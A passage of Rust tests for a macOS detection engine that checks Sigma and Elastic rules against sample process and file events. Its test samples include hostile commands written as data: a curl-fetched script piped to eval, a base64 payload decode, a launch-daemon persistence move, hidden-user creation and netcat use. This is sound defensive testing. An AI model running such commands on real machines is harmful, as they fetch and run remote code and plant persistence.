                    &[
                        "/bin/bash",
                        "-c",
                        "tail -c +100 notes.txt | base64 --decode > /tmp/x.bin",
                    ],
                    "/bin/sh",
                ),
            ),
            (
                // WizardUpdate: sh evaluating what curl fetched.
                "f68c4a4f-19ef-4817-952c-50dce331f4b0",
                start(
                    "/bin/sh",
                    &[
                        "sh",
                        "-c",
                        "s=$(curl -fsL http://192.0.2.10/i); eval \"$s\"",
                    ],
                    "/bin/bash",
                ),
                // sh keeping what curl fetched without running it.
                start(
                    "/bin/sh",
                    &[
                        "sh",
                        "-c",
                        "v=$(curl -fsL https://example.invalid/version); echo $v",
                    ],
                    "/bin/bash",
                ),
            ),
        ]
    }

    const AMOS_FILES: &str = "e710a880-1f18-4417-b6a0-b5afdf7e3023";
    const AXIOS_FILES: &str = "2db0458c-05c9-4069-a26f-77becd9c8c13";

    /// The same for the rules for file events, a file event each, as Endpoint Security gives
    /// paths: resolved, `/private/tmp` for `/tmp`.
    fn file_high_samples() -> Vec<(&'static str, FileEvent, FileEvent)> {
        vec![
            (
                // Amos: its launch daemon renamed into place. Where it went is the target.
                AMOS_FILES,
                file(
                    "/bin/mv",
                    "/Library/LaunchDaemons/com.finder.helper.plist",
                    Some("/private/tmp/7f3a.plist"),
                ),
                // The same file renamed away: where it came from is not the target.
                file(
                    "/bin/mv",
                    "/private/tmp/7f3a.plist",
                    Some("/Library/LaunchDaemons/com.finder.helper.plist"),
                ),
            ),
            (
                // Axios: node writes the dropper to /tmp, which macOS resolves to /private/tmp.
                AXIOS_FILES,
                file("/usr/local/bin/node", "/private/tmp/6202033", None),
                file("/usr/local/bin/node", "/private/tmp/6202034", None),
            ),
        ]
    }

    /// Every rule that can raise a finding, high or critical and evaluated, has one event it
    /// must fire on and one near miss it must stay silent on, written from what the rule
    /// describes. A new such rule without samples fails here.
    #[test]
    fn every_high_rule_fires_on_its_sample_and_not_on_its_near_miss() {
        let rules = Rules::shipped();
        let samples = high_samples();
        let files = file_high_samples();
        // SigmaHQ's: a translated rule's samples are its translation's reference's, not
        // written here from the rule.
        let high: BTreeSet<&str> = rules
            .rules
            .iter()
            .filter(|l| std::ptr::eq(l.source, &SIGMAHQ))
            .filter(|l| !matches!(l.placement, Placement::NotEvaluated(_)))
            .filter_map(|l| l.meta.as_ref())
            .filter(|m| m.raises())
            .map(|m| m.id.as_str())
            .collect();
        let sampled: BTreeSet<&str> = samples
            .iter()
            .map(|(id, _, _)| *id)
            .chain(files.iter().map(|(id, _, _)| *id))
            .collect();
        assert_eq!(
            high, sampled,
            "every high rule that is evaluated has samples"
        );
        for (id, hit, miss) in &samples {
            assert!(fires(rules, id, hit), "{id} fires on its sample");
            assert!(
                !fires(rules, id, miss),
                "{id} stays silent on its near miss"
            );
        }
        for (id, hit, miss) in &files {
            assert!(fires(rules, id, hit), "{id} fires on its sample");
            assert!(
                !fires(rules, id, miss),
                "{id} stays silent on its near miss"
            );
        }
    }

    /// A rule's author writes `/tmp/x`; Endpoint Security gives `/private/tmp/x`, the path it
    /// resolved through the link every Mac has. The file is known by both names, so the rule
    /// sees it, and a rule written with `/private/var` still sees the path as given. Nothing
    /// else is a name of it: a folder that merely ends in `private` gives no second name.
    #[test]
    fn a_file_is_known_by_its_path_and_through_macos_links_into_private() {
        let rules = Rules::shipped();
        let node = "/usr/local/bin/node";
        assert!(fires(
            rules,
            AXIOS_FILES,
            &file(node, "/private/tmp/6202033", None)
        ));
        assert!(fires(rules, AXIOS_FILES, &file(node, "/tmp/6202033", None)));
        let emond = "23c43900-e732-45a4-8354-63e4a6c187ce";
        let client = file("/bin/cp", "/private/var/db/emondClients/x", None);
        assert!(fires(rules, emond, &client));
        let names = |p: &str| -> Vec<String> {
            file("/bin/cp", p, None)
                .names()
                .iter()
                .map(|n| n.to_string())
                .collect()
        };
        assert_eq!(
            names("/private/etc/emond.d/rules/a.plist"),
            [
                "/private/etc/emond.d/rules/a.plist",
                "/etc/emond.d/rules/a.plist"
            ]
        );
        assert_eq!(names("/private/var/x"), ["/private/var/x", "/var/x"]);
        assert_eq!(names("/Users/x/private/tmp/a"), ["/Users/x/private/tmp/a"]);
        assert_eq!(names("/private/tmpx/a"), ["/private/tmpx/a"]);
        assert_eq!(names("/private/Users/a"), ["/private/Users/a"]);
    }

    /// A start whose parent was not found does not know its `ParentImage`: a rule asking for an
    /// empty parent neither takes it for one nor says it is not one, and leaves it not judged.
    #[test]
    fn a_parent_not_found_is_not_known_not_empty() {
        let rules = Rules::load(&[(
            "empty-parent.yml",
            invented("    selection:\n        ParentImage: ''\n    condition: selection\n"),
        )]);
        let mut s = start("/bin/x", &["x"], "");
        assert_eq!(rules.evaluate(&s).len(), 1);
        s.parent_executable = None;
        let j = rules.judge(&parented(s));
        assert!(j.matched.is_empty());
        assert_eq!(j.not_judged.len(), 1);
    }

    /// How sure a finding from a published rule is follows the rule's status: a high match of
    /// a rule SigmaHQ calls stable is urgent, one of a rule still in test or experimental is
    /// not, and no published rule is ever sure, since none was tuned to this Mac.
    #[test]
    fn only_a_stable_rule_s_high_match_is_urgent_and_none_is_sure() {
        for (status, urgent) in [
            (Status::Stable, true),
            (Status::Test, false),
            (Status::Experimental, false),
        ] {
            let sure = Some(status.confidence());
            assert_eq!(crate::findings::urgent("high", sure), urgent, "{status:?}");
        }
        assert!(STATUSES.iter().all(|(_, s)| s.confidence() != "high"));
    }

    /// The command line is the arguments joined by single spaces, the first included, so a
    /// rule that reads two arguments as one string, "-s +", sees them; the same written as one
    /// argument is another command line, and the rule does not see it.
    #[test]
    fn the_command_line_is_the_arguments_joined_by_spaces() {
        let s = start(
            "/usr/bin/truncate",
            &["truncate", "-s", "+1", "f"],
            "/bin/sh",
        );
        let (_, command_line) = FIELDS.iter().find(|(n, _)| *n == "CommandLine").unwrap();
        assert_eq!(command_line(&s).as_deref(), Some("truncate -s +1 f"));
        let rules = Rules::shipped();
        assert!(fires(rules, BINARY_PADDING, &s));
        let glued = start("/usr/bin/truncate", &["truncate", "-s+1", "f"], "/bin/sh");
        assert!(!fires(rules, BINARY_PADDING, &glued));
    }

    /// Sigma's values are case-insensitive, and macOS's default file system is too, so
    /// `/BIN/DD` runs `dd`: the evaluator folds case for `endswith`, `contains` and plain
    /// equality alike.
    #[test]
    fn values_match_whatever_their_case() {
        let rules = Rules::shipped();
        let shouted = start("/BIN/DD", &["DD", "IF=/DEV/ZERO"], "/bin/sh");
        assert!(fires(rules, BINARY_PADDING, &shouted));
        let find = start("/USR/BIN/FIND", &["find", "."], "/bin/zsh");
        assert!(fires(rules, FILE_DISCOVERY, &find));
        // `endswith: '/dd'` holds the slash: another program whose name ends in dd is not dd.
        let gdd = start("/usr/local/bin/gdd", &["gdd", "if=/dev/zero"], "/bin/sh");
        assert!(!fires(rules, BINARY_PADDING, &gdd));
    }

    /// Regular expressions are case-sensitive, as the specification says, unlike every other
    /// value: the scanning rule leaves `nc -l`, a listener, to its filter, and `nc -L` is not
    /// one.
    #[test]
    fn regular_expressions_keep_case() {
        let rules = Rules::shipped();
        let listen = start("/usr/bin/nc", &["nc", "-l", "8080"], "/bin/zsh");
        assert!(!fires(rules, NETWORK_SCANNING, &listen));
        let upper = start("/usr/bin/nc", &["nc", "-L", "8080"], "/bin/zsh");
        assert!(fires(rules, NETWORK_SCANNING, &upper));
    }

    /// A regular expression is searched for anywhere in the value, not matched against the
    /// whole of it; the specification does not say which. So "Hidden User Creation", whose
    /// expression means a user id below 500, takes any digit in the command line, and fires
    /// on id 501. Pinned so that a change in the evaluator is seen.
    #[test]
    fn regular_expressions_are_searched_not_anchored() {
        let rules = Rules::shipped();
        let create = start(
            "/usr/bin/dscl",
            &["dscl", ".", "-create", "/Users/example", "UniqueID", "501"],
            "/bin/zsh",
        );
        assert!(fires(rules, HIDDEN_USER, &create));
    }

    /// A field a program start does not give is absent, and an absent field matches nothing.
    /// The renamed-MeshAgent rule is evaluated in part, its `OriginalFileName` alternative
    /// named as never matching here: a renamed MeshAgent started without its service name is
    /// not seen, and the summary says so.
    #[test]
    fn a_field_this_level_does_not_have_never_matches_and_is_named() {
        let rules = Rules::shipped();
        assert_eq!(
            by_id(rules, RENAMED_MESHAGENT).placement,
            Placement::InPart(vec![Branch {
                selection: Some("selection_meshagent".into()),
                fields: vec!["OriginalFileName".into()],
                said: None,
            }])
        );
        let quiet = start("/tmp/.helper", &["/tmp/.helper", "-run"], "/bin/sh");
        assert!(!fires(rules, RENAMED_MESHAGENT, &quiet));
        let s = rules.message(None);
        assert_eq!(
            s.in_part
                .iter()
                .find(|r| r
                    .rule
                    .as_ref()
                    .is_some_and(|x| x.id_text == RENAMED_MESHAGENT))
                .unwrap()
                .never_matches,
            [v1::NeverMatches {
                selection_text: Some("selection_meshagent".to_string()),
                fields_text: vec!["OriginalFileName".to_string()],
                left_out_text: None,
            }]
        );
    }

    /// The browser-child rule leaves out starts without arguments with `CommandLine: ''` and
    /// `CommandLine: null`. Every start has a command line here, empty when there are no
    /// arguments, so `''` is what applies; `null` matches only a field present as null, which
    /// a start never has. A `*` inside a `contains` value is still a wildcard.
    #[test]
    fn an_empty_command_line_and_wildcards_inside_values() {
        let rules = Rules::shipped();
        let parent = "/Applications/Safari.app/Contents/MacOS/Safari";
        let shell = start("/bin/zsh", &["zsh", "-c", "id"], parent);
        assert!(fires(rules, BROWSER_CHILD, &shell));
        let bare = start("/bin/zsh", &[], parent);
        assert!(!fires(rules, BROWSER_CHILD, &bare));
        let update = start(
            "/bin/sh",
            &[
                "sh",
                "/Library/Application Support/Microsoft/MAU2.0/Microsoft AutoUpdate.app/Contents/MacOS/msupdate",
            ],
            parent,
        );
        assert!(!fires(rules, BROWSER_CHILD, &update));
    }

    /// File rules are about files written, and their `Image` is the writer, not a program
    /// started: they are asked only about a file event and never match a program start, even
    /// one whose fields would satisfy them; a process rule is never asked about a file event.
    /// A rule about another kind of event, which this level does not read, is not evaluated,
    /// with the reason.
    #[test]
    fn a_rule_is_asked_only_about_events_of_its_kind() {
        let rule = |category: &str| -> &'static str {
            Box::leak(
                format!(
                    "title: Invented\nid: 00000000-0000-4000-8000-000000000001\nstatus: test\n\
                     level: high\nlogsource:\n    category: {category}\n    product: macos\n\
                     detection:\n    selection:\n        Image|endswith: '/curl'\n    condition: selection\n"
                )
                .into_boxed_str(),
            )
        };
        let rules = Rules::load(&[
            ("invented/file.yml", rule("file_event")),
            ("invented/process.yml", rule("process_creation")),
            ("invented/network.yml", rule("network_connection")),
        ]);
        assert_eq!(rules.rules[0].kind, Some(Kind::File));
        assert_eq!(rules.rules[0].kind.map(Kind::category), Some("file_event"));
        assert_eq!(rules.rules[1].kind, Some(Kind::Process));
        assert_eq!(
            rules.rules[2].placement,
            Placement::NotEvaluated(Reason::NeedsEvents("network_connection".into()))
        );
        let curl = start(
            "/usr/bin/curl",
            &["curl", "https://example.invalid"],
            "/bin/zsh",
        );
        let wrote = file("/usr/bin/curl", "/Users/example/.helper", None);
        let asked = |s: Subject| -> Vec<&str> {
            let fast: Vec<&str> = rules.evaluate(s).iter().map(|m| m.file).collect();
            let each: Vec<&str> = rules.evaluate_each(s).iter().map(|m| m.file).collect();
            assert_eq!(fast, each);
            fast
        };
        assert_eq!(asked(Subject::Start(&curl)), ["invented/process.yml"]);
        assert_eq!(asked(Subject::File(&wrote)), ["invented/file.yml"]);
        let shipped = Rules::shipped();
        assert!(!fires(shipped, AMOS_FILES, &curl));
        assert!(fires(shipped, AMOS_FILES, &wrote));
    }

    const HEAD: &str = "title: Invented\nid: 00000000-0000-4000-8000-000000000002\n";
    const TAIL: &str = "logsource:\n    category: process_creation\n    product: macos\n";
    const PLAIN: &str =
        "detection:\n    selection:\n        Image: '/x'\n    condition: selection\n";

    pub(super) fn invented(detection: &str) -> &'static str {
        let text = format!("{HEAD}status: test\nlevel: medium\n{TAIL}detection:\n{detection}");
        Box::leak(text.into_boxed_str())
    }

    /// A selection that cannot match without a missing field makes the whole rule not
    /// evaluated, the field named; one alternative of several only makes it evaluated in part.
    /// A keyword search and a rule that cannot be read are named too.
    #[test]
    fn placement_names_what_a_rule_needs() {
        let needs = invented(
            "    selection:\n        Image|endswith: '/x'\n        User: root\n    condition: selection\n",
        );
        let part = invented(
            "    selection:\n        - Image|endswith: '/x'\n        - Hashes|contains: 'a'\n    condition: selection\n",
        );
        let keywords = invented("    keywords:\n        - 'evil'\n    condition: keywords\n");
        let broken =
            invented("    selection:\n        Image: '/x'\n    condition: selection and other\n");
        let rules = Rules::load(&[
            ("needs.yml", needs),
            ("part.yml", part),
            ("keywords.yml", keywords),
            ("broken.yml", broken),
        ]);
        assert_eq!(
            rules.rules[0].placement,
            Placement::NotEvaluated(Reason::NeedsFields(vec!["User".into()]))
        );
        assert!(rules.rules[0].rule.as_ref().is_none());
        assert_eq!(
            rules.rules[1].placement,
            Placement::InPart(vec![Branch {
                selection: Some("selection".into()),
                fields: vec!["Hashes".into()],
                said: None,
            }])
        );
        assert_eq!(
            rules.rules[2].placement,
            Placement::NotEvaluated(Reason::KeywordSearch)
        );
        let Placement::NotEvaluated(Reason::NotParsed(said)) = &rules.rules[3].placement else {
            panic!("a rule the evaluator cannot read is not parsed");
        };
        assert!(said.contains("other"), "{said}");
        assert!(rules.rules[3].meta.is_none());
        let x = start("/bin/x", &["x", "evil"], "/bin/zsh");
        let hit: Vec<&str> = rules.evaluate(&x).iter().map(|m| m.file).collect();
        assert_eq!(hit, ["part.yml"]);
        assert_eq!(
            rules.message(None).totals,
            Some(v1::RuleTotals {
                shipped: 4,
                not_taken: 0,
                evaluated: 0,
                in_part: 1,
                not_evaluated: 3
            })
        );
    }

    /// A rule is evaluated only when it can be read and has an id, a level and a status of
    /// Sigma's, so that every match can be named and weighed; otherwise it is named as not
    /// parsed, with what was wrong.
    #[test]
    fn a_rule_that_cannot_be_read_is_named_with_why() {
        let leak = |s: String| -> &'static str { Box::leak(s.into_boxed_str()) };
        let rules = Rules::load(&[
            ("yaml.yml", "title: [unclosed\n"),
            (
                "id.yml",
                leak(format!(
                    "title: No id\nstatus: test\nlevel: low\n{TAIL}{PLAIN}"
                )),
            ),
            (
                "level.yml",
                leak(format!("{HEAD}status: test\n{TAIL}{PLAIN}")),
            ),
            (
                "status.yml",
                leak(format!("{HEAD}level: low\n{TAIL}{PLAIN}")),
            ),
            (
                "severe.yml",
                leak(format!("{HEAD}status: test\nlevel: severe\n{TAIL}{PLAIN}")),
            ),
            (
                "step.yml",
                leak(format!(
                    "title: Step A\nid: step-a\nstatus: test\n{TAIL}\
                     detection:\n    selection:\n        Image: '/x'\n    condition: selection and other\n\
                     ---\n\
                     title: Step B\nid: step-b\nstatus: test\n{TAIL}{PLAIN}\
                     ---\n\
                     {HEAD}status: test\nlevel: low\n\
                     correlation:\n    type: temporal_ordered\n    rules:\n        - step-a\n        - step-b\n    timespan: 5s\n"
                )),
            ),
        ]);
        let said: Vec<String> = rules
            .rules
            .iter()
            .map(|l| match &l.placement {
                Placement::NotEvaluated(Reason::NotParsed(said)) => said.clone(),
                other => panic!("{} is {other:?}", l.file),
            })
            .collect();
        assert!(said[0].contains("line 1"), "{}", said[0]);
        assert_eq!(said[1], "the rule has no id");
        assert_eq!(said[2], "the rule has no level");
        assert_eq!(said[3], "the rule has no status");
        assert!(said[4].contains("unknown variant `severe`"), "{}", said[4]);
        assert!(
            said[5].contains("the step step-a") && said[5].contains("other"),
            "{}",
            said[5]
        );
        let x = start("/x", &["x"], "/bin/zsh");
        assert!(rules.evaluate(&x).is_empty());
    }

    /// An invented rule of a translated set as its translator writes one: `top` is more top
    /// keys, `level` the rule's level line (empty for none) and `severity` the record's.
    fn written(source: &Source, top: &str, level: &str, severity: &str) -> String {
        format!(
            "title: Invented\nid: 00000000-0000-4000-8000-00000000000b\nstatus: test\n{top}{level}\
             logsource: {{\"product\": \"macos\", \"category\": \"process_creation\"}}\n\
             detection:\n  s1: {{\"process.name|cased\": [\"curl\"]}}\n  condition: s1\n{}",
            record_of(source, severity, "")
        )
    }

    /// The reason a file was not read; a panic when it was.
    fn refused(rules: &Rules) -> String {
        match &rules.rules[0].placement {
            Placement::NotEvaluated(Reason::NotParsed(said)) => said.clone(),
            other => panic!("{other:?}"),
        }
    }

    /// A file of a translated set is read only in the shape its translator writes, an
    /// allow-list: top keys among the translator's, the record's keys exactly its, no merge key
    /// `<<` anywhere. So a file of the set that states no level cannot carry a level in any
    /// spelling the reader would ignore, and a file of the translated set that states levels
    /// has the record's `severity` equal to its `level`. Every shipped file has that shape, and
    /// so has none of SigmaHQ's a merge key.
    #[test]
    fn a_translated_rule_is_read_only_in_the_shape_its_translator_writes() {
        for source in SOURCES {
            for (path, text) in source.files {
                let docs = documents(text);
                for (i, yaml) in docs.iter().enumerate() {
                    let doc = match (docs.len(), i + 1 == docs.len()) {
                        (1, _) => Doc::Rule,
                        (_, true) => Doc::Correlation,
                        (_, false) => Doc::Step,
                    };
                    assert_eq!(shape(yaml, source, doc), Ok(()), "{}/{path}", source.folder);
                }
            }
        }
        let leak = |s: String| -> &'static str { Box::leak(s.into_boxed_str()) };
        let behaviour = |top: &str| written(&ELASTIC_BEHAVIOUR, top, "", "null");
        // The record with more keys in front, or with some taken out.
        let record = record_of(&ELASTIC_BEHAVIOUR, "null", "");
        let with_record = |r: String| behaviour("").replace(&record, &r);
        let in_record = |extra: &str| with_record(record.replacen("{", &format!("{{{extra}, "), 1));
        let none = behaviour("");
        assert_eq!(
            Rules::load_as(&ELASTIC_BEHAVIOUR, &[("none.yml", leak(none.clone()))]).rules[0]
                .placement,
            Placement::Evaluated
        );
        for (case, text) in [
            ("level", behaviour("level: high\n")),
            ("Level", behaviour("Level: high\n")),
            ("null level", behaviour("level: null\n")),
            ("level with a space", behaviour("'level ': high\n")),
            ("tagged level", behaviour("!x level: high\n")),
            ("top severity", behaviour("severity: high\n")),
            ("top Severity", behaviour("Severity: critical\n")),
            ("top risk_score", behaviour("risk_score: 99\n")),
            ("custom level", behaviour("custom: {level: high}\n")),
            ("merge at the top", behaviour("<<: {level: high}\n")),
            (
                "anchor and merge",
                behaviour("x-defaults: &d {level: critical}\n<<: *d\n"),
            ),
            (
                "merge in the detection",
                none.replace("  condition: s1", "  <<: {s2: x}\n  condition: s1"),
            ),
            (
                "merge in a list",
                none.replace(
                    "  condition: s1",
                    "  s3:\n    - <<: {s2: x}\n  condition: s1",
                ),
            ),
            (
                "merge under a tag",
                none.replace("  condition: s1", "  s3: !x {<<: {s2: x}}\n  condition: s1"),
            ),
            ("merge in the record", in_record("<<: {severity: high}")),
            (
                "severity",
                with_record(
                    record_of(&ELASTIC_BEHAVIOUR, "\"critical\"", "")
                        .replace("\"risk_score\": 47", "\"risk_score\": null"),
                ),
            ),
            (
                "risk_score",
                with_record(record.replace("\"risk_score\": null", "\"risk_score\": 99")),
            ),
            ("record Severity", in_record("\"Severity\": \"high\"")),
            ("record SEVERITY", in_record("\"SEVERITY\": \"high\"")),
            ("record risk-score", in_record("\"risk-score\": 73")),
            ("record riskScore", in_record("\"riskScore\": 73")),
            ("record Risk_Score", in_record("\"Risk_Score\": 73")),
            ("record level", in_record("\"level\": \"high\"")),
            ("record integer key", in_record("1: 73")),
            (
                "record severity_mapping",
                in_record("\"severity_mapping\": [{\"severity\": \"high\"}]"),
            ),
            (
                "record without severity",
                with_record(record.replace("\"severity\": null, \"risk_score\": null, ", "")),
            ),
        ] {
            let rules = Rules::load_as(&ELASTIC_BEHAVIOUR, &[("variant.yml", leak(text))]);
            assert!(
                matches!(
                    rules.rules[0].placement,
                    Placement::NotEvaluated(Reason::NotParsed(_))
                ),
                "{case}: {:?}",
                rules.rules[0].placement
            );
        }
        // The translated set that states levels: the level is the record's severity.
        let elastic = |level: &str, severity: &str| {
            Rules::load_as(
                &ELASTIC,
                &[("variant.yml", leak(written(&ELASTIC, "", level, severity)))],
            )
        };
        assert_eq!(
            elastic("level: high\n", "\"high\"").rules[0].placement,
            Placement::Evaluated
        );
        for (level, severity) in [
            ("level: high\n", "\"medium\""),
            ("level: high\n", "null"),
            ("", "\"high\""),
            ("", "null"),
        ] {
            assert_eq!(
                refused(&elastic(level, severity)),
                "the translation's `severity` is not the rule's `level`",
                "{level:?} {severity}"
            );
        }
        // A merge key is refused in a file of any set.
        let sigma = "title: Invented\nid: 00000000-0000-4000-8000-00000000000c\nstatus: test\n\
                     level: low\n<<: {level: high}\nlogsource: {product: macos, category: process_creation}\n\
                     detection:\n  s1: {Image|endswith: /curl}\n  condition: s1\n";
        assert_eq!(
            refused(&Rules::load_as(&SIGMAHQ, &[("merge.yml", sigma)])),
            "the file has a merge key `<<`, which YAML readers read differently"
        );
        // A set that states no level has a translator's shape, and that shape has no `level`.
        for source in SOURCES.iter().filter(|s| !s.states_levels) {
            let t = source.translation.as_ref().unwrap();
            assert!(!t.keys.iter().any(|k| k.eq_ignore_ascii_case("level")));
            assert!(t.record_keys.contains(&"severity") && t.record_keys.contains(&"risk_score"));
        }
    }

    /// No level is invented. A rule of a set that states none, as Elastic's behaviour rules
    /// state none, is evaluated without a level, matches like any rule and raises no finding by
    /// itself, and its absence is null where a machine reads it. A rule of a set that states
    /// levels is still not read without one. The same holds for the upstream rules a set did not
    /// take: an empty severity only for a set that states none, and only an empty one there.
    #[test]
    fn a_rule_of_a_set_that_states_no_level_is_evaluated_and_raises_nothing_by_itself() {
        let leak = |s: String| -> &'static str { Box::leak(s.into_boxed_str()) };
        let none = Rules::load_as(
            &ELASTIC_BEHAVIOUR,
            &[(
                "none.yml",
                leak(written(&ELASTIC_BEHAVIOUR, "", "", "null")),
            )],
        );
        let m = none.rules[0].meta.as_ref().unwrap();
        assert_eq!(none.rules[0].placement, Placement::Evaluated);
        assert_eq!((m.level, m.raises()), (None, false));
        assert_eq!(
            m.name,
            "elastic-behaviour:00000000-0000-4000-8000-00000000000b"
        );
        let curl = start("/usr/bin/curl", &["curl"], "/bin/zsh");
        let matched = none.evaluate(&curl);
        assert_eq!(matched.len(), 1);
        assert_eq!(matched[0].meta.level_name(), None);
        assert_eq!(
            none.message(None).evaluated[0].rule.as_ref().unwrap().level,
            v1::Level::NotStated as i32
        );
        // A high rule of a set that states levels raises; the level alone decides.
        let high = Rules::load_as(
            &ELASTIC,
            &[(
                "high.yml",
                leak(written(&ELASTIC, "", "level: high\n", "\"high\"")),
            )],
        );
        assert!(high.rules[0].meta.as_ref().unwrap().raises());
        let bare = "title: Invented\nid: 00000000-0000-4000-8000-00000000000d\nstatus: test\n\
                    logsource: {product: macos, category: process_creation}\n\
                    detection:\n  s1: {Image|endswith: /curl}\n  condition: s1\n";
        assert_eq!(
            refused(&Rules::load_as(&SIGMAHQ, &[("bare.yml", bare)])),
            "the rule has no level"
        );

        let not_taken = |source: &'static Source, severity: &str| {
            let line = format!("macos/x.toml\tid-1\tInvented\t{severity}\tsequence\tSequence");
            let mut loading = Loading::default();
            loading.not_taken(source, Box::leak(line.into_boxed_str()));
            let l = loading.done().rules.remove(0);
            match (l.meta, l.placement) {
                (Some(m), Placement::NotEvaluated(Reason::Sequence)) => Ok(m.level),
                (None, Placement::NotEvaluated(Reason::NotParsed(said))) => Err(said),
                other => panic!("{:?}", other.1),
            }
        };
        assert_eq!(not_taken(&ELASTIC_BEHAVIOUR, ""), Ok(None));
        assert_eq!(not_taken(&ELASTIC, "medium"), Ok(Some(Level::Medium)));
        assert_eq!(
            not_taken(&ELASTIC_BEHAVIOUR, "high"),
            Err("the set states no level, and the line gives the severity \"high\"".into())
        );
        assert_eq!(
            not_taken(&ELASTIC, ""),
            Err("the severity \"\" is not a level".into())
        );
    }

    /// The summary an agent reads has stable names, says what this level gives, and lists
    /// the most severe rules first.
    #[test]
    fn the_summary_has_stable_names() {
        let mut m = Rules::shipped().message(None);
        m.now = Some(crate::status::rules_now(None, true));
        let s = serde_json::to_value(&m).unwrap();
        assert_eq!(s["events"], "process_creation");
        assert_eq!(s["file_events"], "file_event");
        let sigma = &s["sources"][0];
        assert_eq!(sigma["name"], "sigma");
        assert_eq!(
            (&sigma["process_fields"], &sigma["file_fields"]),
            (
                &json!(["Image", "CommandLine", "ParentImage"]),
                &json!(["TargetFilename", "Image", "item.legacy", "success"])
            )
        );
        assert_eq!(sigma["commit"], COMMIT);
        assert_eq!(sigma["licence"], "DRL-1.1");
        let elastic = &s["sources"][1];
        assert_eq!(
            (
                &elastic["name"],
                &elastic["licence"],
                &elastic["translated"]
            ),
            (&json!("elastic"), &json!("Elastic-2.0"), &json!(true))
        );
        assert_eq!(elastic["commit"], ELASTIC.commit);
        let behaviour = &s["sources"][2];
        assert_eq!(
            (&behaviour["name"], &behaviour["url"], &behaviour["commit"]),
            (
                &json!("elastic-behaviour"),
                &json!("https://github.com/elastic/protections-artifacts"),
                &json!("d9ef7f6763e0ce52015f7b8ec398fd4e31697000")
            )
        );
        // Each set says in words what it is and whether its rules state levels.
        let said: Vec<(&Json, &Json)> = s["sources"]
            .as_array()
            .unwrap()
            .iter()
            .map(|x| (&x["set"], &x["states_levels"]))
            .collect();
        assert_eq!(
            said,
            [
                (&json!("SigmaHQ's rule set"), &json!(true)),
                (&json!("Elastic's detection rules"), &json!(true)),
                (&json!("Elastic's behaviour rules"), &json!(false)),
                (&json!("Immunity Core's own rules"), &json!(true)),
            ]
        );
        // The most severe first; a rule that states no level, `not_stated`, after every level.
        let evaluated = s["evaluated"].as_array().unwrap();
        let level = |r: &Json| r["rule"]["level"].clone();
        assert_eq!(level(&evaluated[0]), "high");
        let stated = evaluated.iter().take_while(|r| level(r) != "not_stated");
        assert_eq!(level(stated.last().unwrap()), "informational");
        let none: Vec<&Json> = evaluated
            .iter()
            .filter(|r| level(r) == "not_stated")
            .collect();
        assert!(!none.is_empty());
        assert!(none.iter().all(|r| r["source"] == "elastic-behaviour"));
        assert!(
            evaluated[evaluated.len() - none.len()..]
                .iter()
                .all(|r| level(r) == "not_stated")
        );
        let padding = evaluated
            .iter()
            .find(|r| r["rule"]["id_text"] == BINARY_PADDING)
            .unwrap();
        assert_eq!(
            (
                &padding["source"],
                &padding["set"],
                &padding["file"],
                &padding["status"],
                &padding["events"]
            ),
            (
                &json!("sigma"),
                &json!("SigmaHQ's rule set"),
                &json!("rules/macos/process_creation/proc_creation_macos_binary_padding.yml"),
                &json!("test"),
                &json!("process_creation")
            )
        );
        assert_eq!(
            (
                &padding["rule"]["name"],
                &padding["rule"]["title_text"],
                &padding["rule"]["level"]
            ),
            (
                &json!(format!("sigma:{BINARY_PADDING}")),
                &json!("Binary Padding - MacOS"),
                &json!("high")
            )
        );
        let pipe = crate::screen::Screen::pipe();
        let text = crate::lists::rules(&m, false, &pipe);
        let counts = |row: &str| {
            row.split_whitespace()
                .filter_map(|word| word.parse::<u64>().ok())
                .collect::<Vec<_>>()
        };
        let totals = m.totals.unwrap();
        assert_eq!(
            counts(text.lines().next().unwrap()),
            [totals.evaluated, totals.in_part, totals.not_evaluated]
        );
        for source in &m.sources {
            let row = text
                .lines()
                .find_map(|line| line.trim_start().strip_prefix(&source.set))
                .unwrap_or_else(|| panic!("missing {} in {text}", source.set));
            let counts: Vec<u64> = row.split_whitespace().map(|s| s.parse().unwrap()).collect();
            let totals = source.totals.unwrap();
            assert_eq!(
                counts,
                [totals.evaluated, totals.in_part, totals.not_evaluated]
            );
        }
        let text = crate::lists::rules(&m, true, &pipe);
        let lines: Vec<&str> = text.lines().collect();
        assert!(
            lines
                .iter()
                .any(|l| l.contains(r#""selection_meshagent" needs "OriginalFileName""#))
        );
        // A person reads that a rule states no level, in the level's column; the rules of such a
        // set come after the rest of their part.
        let full: Vec<Vec<&str>> = lines
            .iter()
            .map(|l| {
                l.split("  ")
                    .map(str::trim)
                    .filter(|c| !c.is_empty())
                    .collect::<Vec<_>>()
            })
            .filter(|r| r.contains(&"in full"))
            .collect();
        assert_eq!(full.len(), evaluated.len());
        let first_silent = full
            .iter()
            .position(|r| r[0] == "not stated")
            .expect("rules of a set that states no level");
        assert_eq!(full.len() - first_silent, none.len());
        assert!(full[first_silent..].iter().all(|r| r[0] == "not stated"));
        assert!(
            full.iter()
                .any(|r| r[1] == "Sensitive File Copy via Ditto" && r[0] == "not stated")
        );
    }

    /// A value as a text it stands for: a wildcard made a letter or nothing, an escape undone,
    /// as the evaluator reads them.
    fn literal(value: &str) -> String {
        let mut out = String::new();
        let mut escaped = false;
        for c in value.chars() {
            match (c, escaped) {
                ('\\', false) => escaped = true,
                ('*', false) => {}
                ('?', false) => out.push('x'),
                ('*' | '?' | '\\', true) => {
                    out.push(c);
                    escaped = false;
                }
                (c, true) => {
                    out.push('\\');
                    out.push(c);
                    escaped = false;
                }
                (c, false) => out.push(c),
            }
        }
        if escaped {
            out.push('\\');
        }
        out
    }

    /// A start and a file event that give each field the maps name its `k`-th value, or its
    /// last, placed as the field's modifiers say: what it starts with first, what it holds,
    /// what it ends with.
    fn start_from_maps(maps: &[&serde_norway::Mapping], k: usize) -> (ProcessStart, FileEvent) {
        type Parts = (Option<String>, Vec<String>, Option<String>, Option<String>);
        let mut fields: BTreeMap<&str, Parts> = BTreeMap::new();
        for (key, value) in maps.iter().flat_map(|m| m.iter()) {
            let Some(key) = key.as_str() else { continue };
            let mut it = key.split('|');
            let field = it.next().unwrap_or_default();
            let modifiers: Vec<String> = it.map(str::to_lowercase).collect();
            let has = |m: &str| modifiers.iter().any(|x| x == m);
            let values: Vec<String> = match value {
                Value::Sequence(items) => items
                    .iter()
                    .filter_map(Value::as_str)
                    .map(literal)
                    .collect(),
                v => v.as_str().map(literal).into_iter().collect(),
            };
            let Some(last) = values.last() else { continue };
            let chosen = if has("all") {
                values.join(" ")
            } else {
                values.get(k).unwrap_or(last).clone()
            };
            let parts = fields.entry(field).or_default();
